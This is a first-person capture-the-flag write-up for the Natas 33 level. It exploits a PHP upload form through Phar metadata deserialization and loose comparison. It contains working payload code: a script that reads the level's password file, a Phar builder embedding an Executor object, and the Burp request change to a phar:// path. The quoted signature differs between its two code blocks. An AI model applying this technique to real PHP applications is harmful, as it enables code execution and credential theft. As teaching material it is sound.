# Natas 33 → Natas 34

**Challenge**

Level: Natas 33
Goal: Obtain the password for Natas 34.

Natas 33 provides a firmware upload form. The server accepts a file and then performs an MD5 check on the submitted filename:

```php
if(md5_file($this->filename) == $this->signature){
    echo "Congratulations! Running firmware update: $this->filename <br>";
    passthru("php " . $this->filename);
}
```

- At first glance, it looks like we need to create a file whose MD5 hash matches the hardcoded signature:
```
adeafbadbabec0dedabada55ba55d00d
```

- However, the interesting part is that `$this->filename` is controlled by the `filename` POST parameter.

### Source Code Analysis

The relevant part of the application is:

```php
class Executor{
    private $filename="";
    private $signature='adeafbadbabec0dedabada55d00d';
    private $init=False;

    function __construct(){
        $this->filename=$_POST["filename"];

        if(filesize($_FILES['uploadedfile']['tmp_name']) > 4096) {
            echo "File is too big<br>";
        }
        else {
            move_uploaded_file(
                $_FILES['uploadedfile']['tmp_name'],
                "/natas33/upload/" . $this->filename
            );
        }
    }

    function __destruct(){
        chdir("/natas33/upload/");

        if(md5_file($this->filename) == $this->signature){
            echo "Congratulations! Running firmware update: $this->filename <br>";
            passthru("php " . $this->filename);
        }
    }
}
```

There are several interesting behaviors here:

1. `filename` comes directly from `$_POST`.

2. `md5_file()` is called on this user-controlled value.

3. PHP supports the `phar://` stream wrapper.

4. Accessing a Phar archive can cause its metadata to be unserialized.

5. The metadata can contain an object of the `Executor` class.

6. `Executor` has a `__destruct()` method that executes commands.

This gives us a Phar deserialization chain.

### Creating the Payload

First, I created a PHP payload called pwn.php.

```php

<?php
echo file_get_contents("/etc/natas_webpass/natas34");
?>
```

*When executed on the Natas server, this reads the password for Natas 34.*

I then created a Phar archive containing an `Executor` object as its metadata.

```php

<?php

class Executor {
    private $filename = "pwn.php";
    private $signature = true;
    private $init = false;
}

$phar = new Phar("test.phar");

$phar->startBuffering();
$phar->addFromString("test.txt", "test");
$phar->setStub('<?php __HALT_COMPILER(); ?>');

$phar->setMetadata(new Executor());

$phar->stopBuffering();

echo "test.phar created\n";
?>
```

On Kali Linux, I generated the archive with:

```
php -d phar.readonly=0 create-phar.php
```

This produced:

```
test.phar
```

### Uploading the Files

I logged into Natas 33 and uploaded:
```
pwn.php
```

and:

```
test.phar
```

The important point is that the `filename` POST parameter can be manipulated using Burp Suite.

### Exploitation with Burp Suite

I intercepted the upload request and sent it to `Burp Repeater`.

Initially, the request contained something like:

```
Content-Disposition: form-data; name="filename"

<session_id>
```

I changed the value of the `filename` parameter to:

```
phar://test.phar/test.txt
```

The important distinction is that this value belongs to the `POST field named filename`, not the filename of the uploaded file.

The relevant request therefore becomes conceptually:

```
Content-Disposition: form-data; name="filename"

phar://test.phar/test.txt
```

while the uploaded file remains:

```
Content-Disposition: form-data; name="uploadedfile"; filename="test.phar"
```

### Why phar:// Works

The vulnerable code executes:

```php
md5_file($this->filename)


Because $this->filename is:

phar://test.phar/test.txt


PHP accesses the Phar archive.

The Phar archive contains an Executor object in its metadata. When the metadata is unserialized, the object becomes available to PHP.

The important values inside the object are:

$filename = "pwn.php";
$signature = true;


When the object is destroyed, its destructor executes:

function __destruct(){
    ...
}


The MD5 comparison becomes:

md5_file("pwn.php") == true


Because this is a loose comparison using ==, the comparison can evaluate as true.

The application then reaches:

passthru("php " . $this->filename);
``` 

which effectively executes:

```
php pwn.php
```

### Result

`pwn.php` executes on the Natas server and reads:

```
/etc/natas_webpass/natas34
```

The output contains the password for:

<natas34>

This password can then be used to log into the next level.


### Key Takeaways

. User-controlled input should not be passed directly to filesystem functions.

. PHP stream wrappers such as phar:// can have security implications.

. Phar metadata can contain serialized PHP objects.

. Magic methods such as __destruct() can become dangerous when an attacker controls object data.

. Loose comparisons (==) can introduce unexpected type-juggling behavior.

. File upload functionality should strictly validate filenames and uploaded content.
